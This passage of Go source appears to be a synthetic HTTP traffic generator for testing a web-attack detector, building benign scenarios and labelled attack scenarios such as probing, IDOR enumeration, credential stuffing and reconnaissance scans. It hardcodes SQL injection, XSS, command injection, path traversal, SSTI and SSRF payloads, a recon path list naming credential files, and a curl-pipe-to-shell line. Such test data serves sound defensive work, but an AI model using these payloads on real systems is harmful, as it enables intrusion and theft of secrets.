	fmt.Fprintf(&sb, "This article documents the update workflow for %s and reviews the stored procedure step by step for new engineers. Every section explains the script configuration and describes how the application reads and writes records safely.\n", topic)
	if idx%2 == 0 {
		fmt.Fprintf(&sb, "Engineers should benchmark the %s path, confirm monitoring alerts, and record the final verification steps for future maintenance.\n", topic)
	}
	return sb.String()
}

func (g *generator) preselectHardPortalPayloads() []textSample {
	screenCfg, err := secvec.DefaultHTTPScreenConfig()
	if err != nil {
		panic(err)
	}
	screenW := new(secvec.HTTPRegionWorkspace)
	defer screenW.Close()
	salt := scenarioSalt(0x4e323750)
	seen := make(map[string]bool)
	perLabel := make(map[string]int)
	out := make([]textSample, 0, 420)
	attempts := 0
	for _, sample := range g.c.hardTech {
		if len(out) >= 420 || attempts >= 1500 {
			break
		}
		if sample.Payload == "" || seen[sample.Payload] || len(sample.Payload) > 2048 {
			continue
		}
		if !strings.HasPrefix(sample.Label, "Benign") {
			continue
		}
		if perLabel[sample.Label] >= 60 {
			continue
		}
		attempts++
		baseMeta := secvec.ObserveMeta{
			RecordID:    uint64(850000 + attempts*4),
			TimestampNs: baseTimestampNs + int64(attempts)*int64(800_000_000),
			TenantSalt:  salt,
			ClientAddr:  ip4(198, 51, 100, 200+attempts%20),
			StatusCode:  200,
			LatencyMs:   float64(22 + attempts%9),
		}
		screen := func(raw []byte, step int) bool {
			meta := baseMeta
			meta.RecordID += uint64(step)
			meta.TimestampNs += int64(step) * int64(200_000_000)
			res, _, err := g.d.ObserveResultInto(raw, screenCfg, nil, screenW, secvec.HTTPInputComplete, meta)
			return err == nil && !res.Alert && res.Coverage.Complete && !res.ProtocolAnomaly
		}
		getRaw := rawGET("portal.example.com", "/api/v1/catalog/search?q="+url.QueryEscape(sample.Payload), browserHeadersTier(0x81, attempts%7, 2))
		if !screen(getRaw, 0) {
			continue
		}
		postBody := jsonBytes(map[string]any{
			"title":   fmt.Sprintf("Operations review %d", attempts),
			"content": sample.Payload,
		})
		postRaw := rawPOST("portal.example.com", "/api/v1/documents/preview",
			browserHeadersTier(0x81, attempts%7, 0)+"Content-Type: application/json\r\n", postBody)
		if !screen(postRaw, 1) {
			continue
		}
		cmsBody := jsonBytes(map[string]any{
			"article_id": 20000,
			"title":      fmt.Sprintf("Operations note %d", attempts),
			"content":    sample.Payload,
		})
		cmsRaw := rawPOST("cms.example.com", "/cms/articles/save",
			browserHeadersTier(0x81, attempts%7, 2)+"Content-Type: application/json\r\n", cmsBody)
		if !screen(cmsRaw, 2) {
			continue
		}
		seen[sample.Payload] = true
		out = append(out, sample)
		perLabel[sample.Label]++
	}
	return out
}

func (g *generator) buildN2(cmsPools map[string][]string) {
	normalPool := g.normalPool

	// N2-1 SPA high-concurrency asset/API burst.
	assets := []string{
		"/static/app.v5.js", "/static/vendor.js", "/static/style.css", "/assets/img/logo.png",
		"/api/v1/catalog?page=1", "/api/v1/cart", "/api/v1/notifications", "/assets/font.woff2",
		"/static/theme.css", "/api/v1/account/preferences", "/assets/icon.svg", "/static/chunk-42.js",
	}
	for i := 0; i < 36; i++ {
		r := g.startScenario("N2", "N2_spa_burst", i, 3, false)
		users := 1 + i%10
		packets := 25 + (i%5)*3
		for k := 0; k < packets; k++ {
			u := k % users
			r.nowNs += int64(8+(i*17+k*5)%23) * int64(1_000_000)
			route := assets[(i+k)%len(assets)]
			status := 200
			if strings.HasPrefix(route, "/static/") || strings.HasPrefix(route, "/assets/") {
				if k%3 == 0 {
					status = 304
				}
			}
			headers := browserHeadersTier(r.groupID, u, i%3)
			if strings.HasSuffix(route, ".js") || strings.HasSuffix(route, ".css") {
				headers += "Accept: */*\r\nReferer: https://shop.example.com/\r\n"
			}
			raw := rawGET("shop.example.com", route, headers)
			meta := secvec.ObserveMeta{ClientAddr: ip4(203, 0, 113, 60+u%8), StatusCode: status, LatencyMs: float64(8 + k%6)}
			r.httpObserve(raw, meta, 0)
		}
		r.finish()
	}

	// N2-2 corporate NAT office.
	for i := 0; i < 36; i++ {
		r := g.startScenario("N2", "N2_corporate_nat", i, 3, false)
		users := 6 + i%15
		for u := 0; u < users; u++ {
			packets := 1
			if (i+u)%2 == 0 {
				packets = 2
			}
			for k := 0; k < packets; k++ {
				r.nowNs += int64(220+(i*47+u*71+k*31)%950) * int64(1_000_000)
				headers := browserHeadersTier(r.groupID, u, i%3)
				var raw []byte
				if k == 0 {
					path := fmt.Sprintf("/api/v1/tickets?assignee=user%d&page=1", u)
					raw = rawGET("portal.example.com", path, headers)
				} else {
					payload := pickSample(normalPool, i*89+u*13)
					headers += "Content-Type: application/json\r\n"
					body := jsonBytes(map[string]any{"ticket_id": 9000 + u, "comment": payload})
					raw = rawPOST("portal.example.com", "/api/v1/tickets/reply", headers, body)
				}
				meta := secvec.ObserveMeta{ClientAddr: ip4(198, 51, 100, 60+i%5), StatusCode: 200, LatencyMs: float64(18 + (i+u)%14)}
				r.httpObserve(raw, meta, 0)
			}
		}
		r.finish()
	}

	// N2-3 multi-author CMS technical docs from hard-negative dataset snippets.
	poolNames := make([]string, 0, len(cmsPools))
	for name, pool := range cmsPools {
		if len(pool) > 0 {
			poolNames = append(poolNames, name)
		}
	}
	// Deterministic order across map iteration.
	for a := 0; a < len(poolNames); a++ {
		for b := a + 1; b < len(poolNames); b++ {
			if poolNames[b] < poolNames[a] {
				poolNames[a], poolNames[b] = poolNames[b], poolNames[a]
			}
		}
	}
	if len(poolNames) == 0 {
		poolNames = []string{"BenignDoc"}
		cmsPools["BenignDoc"] = []string{
			"# Database migration guide\n\nReview the schema increment, verify index coverage, and confirm rollback notes before production rollout.\n",
			"# API deployment notes\n\nMeasure latency after the configuration update and check structured logs for expected request routing behavior.\n",
		}
	}
	hardTechPool := make([]string, 0, 280)
	for _, name := range poolNames {
		for _, content := range cmsPools[name] {
			hardTechPool = append(hardTechPool, content)
		}
	}
	for i := 0; i < 36; i++ {
		r := g.startScenario("N2", "N2_corporate_cms_docs", i, 3, false)
		highVolume := i%2 == 0
		authors := 3 + i%10
		requests := authors
		if highVolume {
			authors = 8 + i%5
			requests = 80 + (i*17)%61
		}
		tier := i % 3
		steadyMode := i % 4
		for k := 0; k < requests; k++ {
			u := k % authors
			delay := 400 + (i*67+k*131+u*29)%2200
			switch steadyMode {
			case 0:
				delay = 80
			case 1:
				delay = 150
			}
			r.nowNs += int64(delay) * int64(1_000_000)
			var content string
			if len(hardTechPool) > 0 && (i*3+k)%5 == 4 {
				content = hardTechPool[(i*31+k*7)%len(hardTechPool)]
			} else {
				content = cmsTechnicalDoc(i*53 + k)
			}
			path := "/cms/articles/save"
			if k%3 == 0 {
				path += "?autosave=1"
			}
			body := jsonBytes(map[string]any{
				"article_id": 60000 + k,
				"title":      fmt.Sprintf("Operations guide %d", i),
				"content":    content,
			})
			headers := browserHeadersTier(r.groupID, u, tier) + "Content-Type: application/json\r\n"
			raw := rawPOST("cms.example.com", path, headers, body)
			meta := secvec.ObserveMeta{ClientAddr: ip4(203, 0, 113, 80+u%6), StatusCode: 200, LatencyMs: float64(25 + (i+u+k)%12)}
			r.httpObserve(raw, meta, 0)
		}
		r.finish()
	}

	// N2-4 microservice health and webhook polling.
	for i := 0; i < 36; i++ {
		r := g.startScenario("N2", "N2_microservice_polling", i, 3, false)
		intervalMs := []float64{1000, 5000, 10000}[i%3]
		services := 1 + i%3
		packets := 8 + i%9
		for k := 0; k < packets; k++ {
			svc := k % services
			r.nowNs += int64(intervalMs) * int64(1_000_000)
			headers := fmt.Sprintf("User-Agent: kube-probe/1.29\r\nAccept: application/json\r\nX-Service-Token: svc-token-%d-%d\r\nCookie: connect.sid=s%%3Asvc-%d-%d%%3D\r\n",
				r.groupID, svc, r.groupID, svc)
			var raw []byte
			if (i+k)%2 == 0 {
				raw = rawGET("svc.example.com", "/healthz", headers)
			} else {
				headers += "Content-Type: application/json\r\n"
				body := jsonBytes(map[string]any{"event": "invoice.paid", "id": 1000 + k, "status": "ok"})
				raw = rawPOST("svc.example.com", "/api/v1/webhooks/events", headers, body)
			}
			meta := secvec.ObserveMeta{ClientAddr: ip4(10, 2, 0, 10+svc), StatusCode: 200, LatencyMs: 12}
			r.httpObserve(raw, meta, 0)
		}
		r.finish()
	}

	// N2-5 normal pagination and own-order browsing.
	for i := 0; i < 36; i++ {
		r := g.startScenario("N2", "N2_pagination_own_orders", i, 3, false)
		users := 1 + i%4
		if i%2 == 0 {
			for page := 1; page <= 8; page++ {
				for u := 0; u < users; u++ {
					r.nowNs += int64(260+(page*173+u*211+i*37)%700) * int64(1_000_000)
					path := fmt.Sprintf("/api/v1/catalog?page=%d&limit=20", page)
					raw := rawGET("shop.example.com", path, browserHeadersTier(r.groupID, u, i%3))
					meta := secvec.ObserveMeta{ClientAddr: ip4(203, 0, 113, 100+u), StatusCode: 200, LatencyMs: float64(20 + page%9)}
					r.httpObserve(raw, meta, 0)
				}
			}
		} else {
			for u := 0; u < users; u++ {
				orderBase := 50000 + u*100 + i*3
				for k := 0; k < 2+(u+i)%3; k++ {
					r.nowNs += int64(320+(k*197+u*149+i*53)%780) * int64(1_000_000)
					path := fmt.Sprintf("/api/v1/orders/%d", orderBase+k*3)
					raw := rawGET("shop.example.com", path, browserHeadersTier(r.groupID, u, i%3))
					meta := secvec.ObserveMeta{ClientAddr: ip4(203, 0, 113, 120+u), StatusCode: 200, LatencyMs: float64(19 + k%7)}
					r.httpObserve(raw, meta, 0)
				}
			}
		}
		r.finish()
	}

	// N2-6 benign login typo recovery (1-2 401 then 200 OK browsing).
	for i := 0; i < 36; i++ {
		r := g.startScenario("N2", "N2_login_typo_recovery", i, 3, false)
		typos := 1 + i%2
		users := 1 + i%2
		for u := 0; u < users; u++ {
			for t := 0; t < typos; t++ {
				r.nowNs += int64(900+(i*71+u*113+t*47)%700) * int64(1_000_000)
				headers := browserHeadersTier(r.groupID, u, i%3) + "Content-Type: application/json\r\n"
				body := jsonBytes(map[string]any{"username": fmt.Sprintf("employee%d", u), "password": fmt.Sprintf("wrong-pass%d", t)})
				raw := rawPOST("portal.example.com", "/api/v1/auth/login", headers, body)
				meta := secvec.ObserveMeta{ClientAddr: ip4(198, 51, 100, 170+u), StatusCode: 401, LatencyMs: 28}
				r.httpObserve(raw, meta, 0)
			}
			r.nowNs += int64(1400) * int64(1_000_000)
			headers := browserHeadersTier(r.groupID, u, i%3) + "Content-Type: application/json\r\n"
			body := jsonBytes(map[string]any{"username": fmt.Sprintf("employee%d", u), "password": "correct-password"})
			r.httpObserve(rawPOST("portal.example.com", "/api/v1/auth/login", headers, body),
				secvec.ObserveMeta{ClientAddr: ip4(198, 51, 100, 170+u), StatusCode: 200, LatencyMs: 21}, 0)
			for k := 0; k < 4; k++ {
				r.nowNs += int64(380+(k*211+i*67)%620) * int64(1_000_000)
				path := []string{"/api/v1/account/profile", "/api/v1/orders", "/api/v1/notifications", "/api/v1/settings"}[k%4]
				raw := rawGET("portal.example.com", path, browserHeadersTier(r.groupID, u, i%3))
				r.httpObserve(raw, secvec.ObserveMeta{ClientAddr: ip4(198, 51, 100, 170+u), StatusCode: 200, LatencyMs: 19}, 0)
			}
		}
		r.finish()
	}

	// N2-7 hard-negative corporate portal traffic over NAT egress IPs.
	hardPortalPool := g.preselectHardPortalPayloads()
	for i := 0; i < 40; i++ {
		r := g.startScenario("N2", "N2_hard_negative_corporate_portal", i, 3, false)
		users := 10 + i%6
		routeTotal := 80 + (i*17)%61
		maxRouteTotal := 50 * users / 4
		if routeTotal > maxRouteTotal {
			routeTotal = maxRouteTotal
		}
		if routeTotal < 80 {
			routeTotal = 80
		}
		total := routeTotal * 4
		tier := i % 3
		pacing := i % 4
		egressCount := 2 + i%2
		for k := 0; k < total; k++ {
			u := k % users
			delay := 150 + (i*41+k*47+u*23)%650
			switch pacing {
			case 0:
				delay = 180
			case 1:
				delay = 220
			case 2:
				delay = 300
			}
			r.nowNs += int64(delay) * int64(1_000_000)
			var payload string
			if len(hardPortalPool) > 0 {
				payload = hardPortalPool[(i*131+k*17)%len(hardPortalPool)].Payload
			} else {
				payload = pickSample(normalPool, i*89+k*13)
			}
			endpoint := (k/users + k + i) % 4
			headers := browserHeadersTier(r.groupID, u, tier)
			var raw []byte
			switch endpoint {
			case 0:
				raw = rawGET("portal.example.com", "/api/v1/catalog/search?q="+url.QueryEscape(payload), headers)
			case 1:
				raw = rawGET("portal.example.com", "/portal/articles?filter="+url.QueryEscape(payload), headers)
			case 2:
				body := jsonBytes(map[string]any{
					"title":   fmt.Sprintf("Operations review %d", k),
					"content": payload,
				})
				raw = rawPOST("portal.example.com", "/api/v1/documents/preview", headers+"Content-Type: application/json\r\n", body)
			default:
				body := jsonBytes(map[string]any{
					"article_id": 20000,
					"title":      fmt.Sprintf("Operations note %d", k),
					"content":    payload,
				})
				raw = rawPOST("cms.example.com", "/cms/articles/save", headers+"Content-Type: application/json\r\n", body)
			}
			meta := secvec.ObserveMeta{
				ClientAddr: ip4(198, 51, 100, 230+u%egressCount),
				StatusCode: 200,
				LatencyMs:  float64(20 + (i+u+k)%12),
			}
			r.httpObserve(raw, meta, 0)
		}
		r.finish()
	}
}

func (g *generator) attackPayload(kind string, idx int) string {
	pool := g.c.attackKinds[kind]
	if len(pool) == 0 {
		switch kind {
		case "sqli":
			return "' OR '1'='1"
		case "xss":
			return "<svg/onload=alert(1)>"
		case "cmdi":
			return "$(id)"
		case "path":
			return "../../../etc/passwd"
		case "ssti":
			return "{{7*7}}"
		default:
			return "http://169.254.169.254/latest/meta-data/"
		}
	}
	return pool[idx%len(pool)]
}

func subtleProbe(kind string, idx int) string {
	switch kind {
	case "sqli":
		variants := []string{"'", "''", "') AND ('1'='1", "' OR '1'='1", "' AND 1=2--", "%27", "1' UNION SELECT NULL--", "') OR ('x'='x"}
		return variants[idx%len(variants)]
	case "xss":
		variants := []string{"<svg/onload=alert(1)>", "\"><svg onload=alert(1)>", "<img src=x onerror=alert(1)>", "javascript:alert(1)", "'>\"><script>alert(1)</script>"}
		return variants[idx%len(variants)]
	case "cmdi":
		variants := []string{"$(id)", "`whoami`", "127.0.0.1; cat /etc/passwd", "|id", "&& uname -a"}
		return variants[idx%len(variants)]
	case "path":
		variants := []string{"../../etc/passwd", "..%2f..%2fetc%2fshadow", "../../../var/www/.env", "....//....//etc/passwd", "/..;/..;/WEB-INF/web.xml"}
		return variants[idx%len(variants)]
	case "ssti":
		variants := []string{"{{7*7}}", "{{8*8}}", "${7*7}", "<%= 7*7 %>", "#{7*7}"}
		return variants[idx%len(variants)]
	default:
		variants := []string{"'", "{{7*7}}", "../../etc/passwd", "<svg/onload=alert(1)>", "$(id)"}
		return variants[idx%len(variants)]
	}
}

func mutateProbe(payload string, idx int) string {
	switch idx % 5 {
	case 0:
		if len(payload) > 24 {
			return payload[:len(payload)/2]
		}
		return payload
	case 1:
		return "note " + payload + " draft"
	case 2:
		return "preview " + payload
	case 3:
		return payload + "\x00"
	default:
		return payload
	}
}

func randomLook(seed int) float64 {
	x := float64((seed*1103515245+12345)&0x7fffffff) / float64(0x7fffffff)
	return x
}

func (g *generator) buildP1BlindProbe() {
	routes := []string{"/api/v1/catalog/search", "/product", "/api/v1/items", "/search"}
	kinds := []string{"sqli", "xss", "cmdi", "ssti", "path"}
	for i := 0; i < 80; i++ {
		r := g.startScenario("P1", "P1_blind_probe", i, 3, true)
		packets := 4 + (i%5)*2
		if i%11 == 0 {
			packets = 20 + i%5
		}
		route := routes[i%len(routes)]
		host := "shop.example.com"
		headers := browserHeaders(r.groupID, i%3)
		headers = strings.Replace(headers, "Accept: text/html", "Accept: application/json,text/html", 1)
		for k := 0; k < packets; k++ {
			base := 200
			if i%13 == 0 {
				base = 2500 + (k%4)*4000
			} else {
				base = 200 + (i%8)*250
			}
			iat := float64(base) + randomLook(i*97+k*31)*260
			if iat > 25000 {
				iat = 25000
			}
			r.nowNs += int64(iat * 1e6)
			kind := kinds[(i+k)%len(kinds)]
			payload := mutateProbe(g.attackPayload(kind, i*13+k*7), k+i)
			status := 200
			if (i+k)%13 == 7 {
				status = 403
			}
			var raw []byte
			if (i+k)%4 == 0 {
				headers2 := headers + "Content-Type: application/json\r\n"
				body := jsonBytes(map[string]any{"query": payload, "page": k})
				raw = rawPOST(host, route, headers2, body)
			} else {
				path := route + "?q=" + url.QueryEscape(payload) + "&id=" + strconv.Itoa(100+k)
				raw = rawGET(host, path, headers)
			}
			r.httpObserve(raw, secvec.ObserveMeta{
				ClientAddr: ip4(203, 0, 113, 200+i%20),
				StatusCode: status,
				LatencyMs:  float64(22 + (i+k)%15),
			}, 1)
		}
		r.finish()
	}
}

func (g *generator) buildP1SequentialIDOR() {
	steps := []int{1, -1, 2, 5, 1, 1, 2, -2, 3, 1}
	for i := 0; i < 80; i++ {
		r := g.startScenario("P1", "P1_sequential_idor", i, 3, true)
		packets := 8 + (i%5)*4
		if i%13 == 0 {
			packets = 40 + i%9
		}
		mode := i % 4
		host := "api.example.com"
		headers := browserHeaders(r.groupID, i%3)
		headers += "Accept: application/json\r\n"
		id := int64(10000 + (i%17)*100)
		for k := 0; k < packets; k++ {
			iat := float64(150 + (k%5)*35 + (i%7)*10)
			r.nowNs += int64(iat * 1e6)
			var raw []byte
			status := 200
			if k%4 == 3 {
				status = 403
			}
			switch mode {
			case 0:
				path := fmt.Sprintf("/api/v2/orders/%d", id)
				raw = rawGET(host, path, headers)
			case 1:
				path := fmt.Sprintf("/api/v2/invoices?invoice_id=%d&limit=20", id)
				raw = rawGET(host, path, headers)
			case 2:
				h2 := headers + "Content-Type: application/json\r\n"
				body := jsonBytes(map[string]any{"account_id": id, "include": "summary"})
				raw = rawPOST(host, "/api/v2/accounts/lookup", h2, body)
			default:
				path := fmt.Sprintf("/api/v2/users/%d/profile", id)
				raw = rawGET(host, path, headers)
			}
			step := steps[(k+i)%len(steps)]
			id += int64(step)
			if id < 100 {
				id = 100 + int64(k)
			}
			r.httpObserve(raw, secvec.ObserveMeta{
				ClientAddr: ip4(198, 51, 100, 40+i%12),
				StatusCode: status,
				LatencyMs:  float64(16 + k%9),
			}, 2)
		}
		r.finish()
	}
}

func (g *generator) buildP1CredentialStuffing() {
	passwords := []string{"Summer2026!", "P@ssw0rd123", "welcome2025", "letmein99", "admin1234", "qwerty2026"}
	for i := 0; i < 80; i++ {
		r := g.startScenario("P1", "P1_credential_stuffing", i, 3, true)
		packets := 8 + (i%5)*4
		if i%13 == 0 {
			packets = 40 + i%9
		}
		sharedIP := ip4(198, 51, 100, 220+i%15)
		useTool := i%3 != 0
		route := "/api/v1/auth/login"
		if i%4 == 0 {
			route = "/api/v1/account/me"
		}
		for k := 0; k < packets; k++ {
			iat := float64(90 + (k%4)*25 + (i%5)*12)
			r.nowNs += int64(iat * 1e6)
			ua := browserUA(i + k)
			if useTool {
				ua = toolUA(i + k)
			}
			token := fmt.Sprintf("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%03dIn0.sig%016x",
				(i*37+k)%1000, uint64(i+1)*0x9e3779b97f4a7c15+uint64(k)*0x94d049bb133111eb)
			headers := fmt.Sprintf("User-Agent: %s\r\nAccept: application/json\r\nAccept-Encoding: gzip, deflate\r\nAuthorization: Bearer %s\r\nCookie: connect.sid=s%%3Arot-%d-%d%%3D\r\n",
				ua, token, i, k)
			status := 401
			if k%5 == 0 {
				status = 403
			} else if k%17 == 0 {
				status = 200
			}
			var raw []byte
			if route == "/api/v1/account/me" {
				raw = rawGET("auth.example.com", route, headers)
			} else {
				headers += "Content-Type: application/json\r\n"
				body := jsonBytes(map[string]any{
					"username": fmt.Sprintf("user%04d", (i*53+k*7)%9000),
					"password": passwords[(i+k)%len(passwords)],
					"token":    token,
				})
				raw = rawPOST("auth.example.com", route, headers, body)
			}
			r.httpObserve(raw, secvec.ObserveMeta{
				ClientAddr: sharedIP,
				StatusCode: status,
				LatencyMs:  float64(14 + k%8),
			}, 3)
		}
		r.finish()
	}
}

func (g *generator) buildP1ReconScan() {
	paths := []string{
		"/.env", "/.git/config", "/admin", "/admin/login", "/actuator", "/actuator/env",
		"/actuator/health", "/api/debug", "/api/v1/debug/vars", "/server-status", "/phpinfo.php",
		"/wp-admin", "/wp-config.php.bak", "/backup.zip", "/config.json", "/api/v1/config",
		"/.aws/credentials", "/.docker/config.json", "/console", "/manager/html", "/solr/admin",
		"/swagger.json", "/openapi.json", "/graphql", "/metrics", "/debug/pprof", "/cgi-bin/test",
		"/shell.php", "/vendor/composer.json", "/package.json", "/composer.lock", "/db.sql",
		"/dump.sql", "/api/v2/internal", "/.well-known/security.txt", "/api/v1/users",
		"/api/v1/orders", "/robots.txt", "/sitemap.xml", "/server-info",
	}
	statuses := []int{404, 404, 404, 403, 404, 500, 404, 403, 200, 302}
	for i := 0; i < 80; i++ {
		r := g.startScenario("P1", "P1_recon_scan", i, 1, true)
		packets := 10 + (i%5)*5
		if i%17 == 0 {
			packets = 42 + i%9
		}
		session := fmt.Sprintf("Cookie: connect.sid=s%%3Arecon-%d%%3D\r\n", r.groupID)
		for k := 0; k < packets; k++ {
			r.nowNs += int64(70+(i*41+k*29)%240) * int64(1_000_000)
			route := paths[(i*7+k*3)%len(paths)]
			ua := g.c.reconUA[(i+k)%len(g.c.reconUA)]
			if k%3 == 1 {
				ua = browserUA(i + k)
			}
			headers := fmt.Sprintf("User-Agent: %s\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n%s",
				ua, session)
			status := statuses[(i+k)%len(statuses)]
			raw := rawGET("target.example.com", route, headers)
			r.httpObserve(raw, secvec.ObserveMeta{
				ClientAddr: ip4(203, 0, 113, 30+i%15),
				StatusCode: status,
				LatencyMs:  float64(10 + k%12),
			}, 4)
		}
		r.finish()
	}
}

func (g *generator) buildP1DistributedCampaign() {
	kinds := []string{"sqli", "xss", "ssti", "path"}
	for i := 0; i < 80; i++ {
		r := g.startScenario("P1", "P1_distributed_campaign", i, (1<<uint8(secvec.ClusterViewCampaign))|(1<<uint8(secvec.ClusterViewRouteShape)), true)
		packets := 12 + (i%5)*4
		if i%19 == 0 {
			packets = 42 + i%7
		}
		kind := kinds[i%len(kinds)]
		ua := toolUA(i)
		if i%4 == 0 {
			ua = browserUA(i)
		}
		host := "edge.example.com"
		route := "/api/v1/render/preview"
		if i%3 == 0 {
			route = "/api/v1/catalog/search"
		}
		for k := 0; k < packets; k++ {
			r.nowNs += int64(90+(i*53+k*37)%280) * int64(1_000_000)
			probe := subtleProbe(kind, i*7+k*3)
			headers := fmt.Sprintf("User-Agent: %s\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\nCache-Control: no-cache\r\n", ua)
			if k%4 == 0 {
				headers += fmt.Sprintf("X-Trace-Id: tr-%d-%d\r\n", i, k)
			}
			path := route + "?q=" + url.QueryEscape(probe) + "&node=" + strconv.Itoa((i+k)%50)
			raw := rawGET(host, path, headers)
			status := 200
			if k%11 == 0 {
				status = 403
			}
			// Distinct proxy IP per source packet; same client/tool stack merges
			// in the Campaign view while every actor stays isolated.
			ip := ip4(10, 1+(i%200), (k/250)%250, 1+k%250)
			r.httpObserve(raw, secvec.ObserveMeta{
				ClientAddr: ip,
				StatusCode: status,
				LatencyMs:  float64(11 + k%8),
			}, 5)
		}
		r.finish()
	}
}

func (g *generator) buildP1AutomatedCadence() {
	paths := []string{"/api/v1/items", "/api/v1/status", "/.well-known/openapi.json", "/pixel/sync", "/api/v1/schema"}
	for i := 0; i < 80; i++ {
		r := g.startScenario("P1", "P1_automated_cadence", i, 1, true)
		packets := 8 + (i%5)*2
		if i%11 == 0 {
			packets = 20 + i%5
		}
		pattern := i % 4
		host := "agent.example.com"
		headers := fmt.Sprintf("Accept: application/json\r\nCookie: connect.sid=s%%3Aauto-%d%%3D\r\n", r.groupID)
		var tls *secvec.TLSInfo
		if i%5 == 0 {
			headers += "User-Agent: " + browserUA(i) + "\r\n"
			tls = &secvec.TLSInfo{
				Present: true, Version: 0x0303, CipherCount: 4, ExtensionCount: 4,
				ALPN: "http/1.1", SNI: host, SelfSignedOrBad: true,
			}
		} else {
			headers += "User-Agent: " + toolUA(i) + "\r\n"
		}
		for k := 0; k < packets; k++ {
			var dtMs float64
			switch pattern {
			case 0:
				dtMs = 250
			case 1:
				dtMs = 1000
			case 2:
				dtMs = 5000 * (0.9 + 0.2*randomLook(i*71+k*13))
			default:
				pauses := []float64{900, 1800, 3200, 1200, 5200, 1500, 4200, 2400, 6100}
				dtMs = pauses[(i+k)%len(pauses)]
			}
			r.nowNs += int64(dtMs * 1e6)
			route := paths[(i+k)%len(paths)]
			if pattern == 0 || pattern == 1 {
				route = paths[i%len(paths)]
			}
			probe := subtleProbe([]string{"sqli", "xss", "path", "cmdi"}[i%4], i*5+k)
			if k%3 == 0 {
				path := route + "?probe=" + url.QueryEscape(probe)
				raw := rawGET(host, path, headers)
				r.httpObserve(raw, secvec.ObserveMeta{
					ClientAddr: ip4(198, 51, 100, 70+i%12),
					StatusCode: 200,
					LatencyMs:  float64(18 + k%9),
					TLS:        tls,
				}, 6)
			} else {
				raw := rawGET(host, route, headers)
				r.httpObserve(raw, secvec.ObserveMeta{
					ClientAddr: ip4(198, 51, 100, 70+i%12),
					StatusCode: 200,
					LatencyMs:  float64(18 + k%9),
					TLS:        tls,
				}, 6)
			}
		}
		r.finish()
	}
}

func (g *generator) buildP1RareOutlierDiluted() {
	normalPool := g.normalPool
	outlierPayloads := []string{
		"../../../../etc/passwd%00", "' OR '1'='1'--", "<svg/onload=alert(1)>",
		"{{7*7}}", "$(curl -s http://198.51.100.9/p.sh|sh)", "..%252f..%252fetc%252fshadow",
	}
	kinds := []string{"path", "sqli", "xss", "ssti", "cmdi", "path"}
	for i := 0; i < 80; i++ {
		r := g.startScenario("P1", "P1_rare_outlier_diluted", i, 1<<uint8(secvec.ClusterViewRouteShape), true)
		baseline := 100 + (i%5)*15
		route := "/api/v1/search"
		host := "portal.example.com"
		users := 4 + i%6
		for k := 0; k < baseline; k++ {
			r.nowNs += int64(110+(i*31+k*17)%190) * int64(1_000_000)
			u := k % users
			payload := pickSample(normalPool, i*113+k*7+u*19)
			path := route + "?q=" + url.QueryEscape(payload) + "&page=" + strconv.Itoa(1+k%8)
			raw := rawGET(host, path, browserHeaders(r.groupID, u))
			r.httpObserve(raw, secvec.ObserveMeta{
				ClientAddr: ip4(203, 0, 113, 20+u),
				StatusCode: 200,
				LatencyMs:  float64(17 + k%11),
			}, 0)
		}
		outliers := 2 + i%7
		for k := 0; k < outliers; k++ {
			r.nowNs += int64(75+(i*29+k*23)%120) * int64(1_000_000)
			payload := outlierPayloads[(i+k)%len(outlierPayloads)]
			if k%2 == 1 {
				payload = mutateProbe(g.attackPayload(kinds[(i+k)%len(kinds)], i*11+k*5), k)
			}
			path := route + "?q=" + url.QueryEscape(payload) + "&debug=" + strconv.Itoa(k)
			headers := browserHeaders(r.groupID, 8+k) + "X-Forwarded-For: 198.51.100." + strconv.Itoa(90+k) + "\r\n"
			raw := rawGET(host, path, headers)
			r.httpObserve(raw, secvec.ObserveMeta{
				ClientAddr: ip4(198, 51, 100, 90+k),
				StatusCode: 200,
				LatencyMs:  float64(25 + k%7),
			}, 7)
		}
		r.finish()
	}
}

func (g *generator) buildP2Diluted() {
	normalPool := g.normalPool
	multipliers := []int{5, 6, 8, 10, 12, 16, 20, 40, 80}
	kinds := []string{"sqli", "path", "cmdi", "xss"}
	for i := 0; i < 160; i++ {
		r := g.startScenario("P2", "P2_diluted", i, 3, true)
		mult := multipliers[i%len(multipliers)]
		nAttacks := 1 + i%4
		if mult > 12 {
			nAttacks = 1 + i%2
		}
		if mult >= 40 {
			nAttacks = 1
		}
		nNormal := mult * nAttacks
		if nNormal < 5 {
			nNormal = 5
		}
		mode := i % 4
		kind := kinds[i%len(kinds)]
		host := "portal.example.com"
		route := "/api/v1/search"
		if mode == 3 {
			route = "/api/v1/documents/preview"
		}
		sessionHeaders := browserHeaders(r.groupID, i%3)
		attackerIP := ip4(198, 51, 100, 130+i%20)
		normalPayload := func(k int) string {
			return pickSample(normalPool, i*73+k*17+i%11)
		}
		attackPayload := func(k int) string {
			return g.attackPayload(kind, i*19+k*7)
		}
		emitNormal := func(k int) {
			r.nowNs += int64(120+(i*43+k*67)%650) * int64(1_000_000)
			payload := normalPayload(k)
			var raw []byte
			if mode == 3 {
				headers := sessionHeaders + "Content-Type: application/json\r\n"
				body := jsonBytes(map[string]any{"title": fmt.Sprintf("Draft %d", k), "content": payload + " Please review the deployment checklist and operational notes for this service."})
				raw = rawPOST(host, route, headers, body)
			} else {
				path := route + "?q=" + url.QueryEscape(payload)
				raw = rawGET(host, path, sessionHeaders)
			}
			r.httpObserve(raw, secvec.ObserveMeta{ClientAddr: attackerIP, StatusCode: 200, LatencyMs: float64(18 + k%10)}, 0)
		}
		emitAttack := func(k int) {
			r.nowNs += int64(110+(i*37+k*59)%500) * int64(1_000_000)
			probe := attackPayload(k)
			if k%2 == 1 {
				probe = mutateProbe(probe, k)
			}
			var raw []byte
			if mode == 3 {
				headers := sessionHeaders + "Content-Type: application/json\r\n"
				body := jsonBytes(map[string]any{
					"title":   fmt.Sprintf("Quarterly operations note %d", k),
					"content": "Please review the quarterly operations summary and document the deployment checklist for the engineering team. " + normalPayload(k+3),
				})
				path := route + "?q=" + url.QueryEscape(probe)
				raw = rawPOST(host, path, headers, body)
			} else {
				path := route + "?q=" + url.QueryEscape(probe)
				raw = rawGET(host, path, sessionHeaders)
			}
			r.httpObserve(raw, secvec.ObserveMeta{ClientAddr: attackerIP, StatusCode: 200, LatencyMs: float64(16 + k%9)}, 7)
		}
		switch mode {
		case 0: // normal traffic precedes the attack probes (pre-dilution)
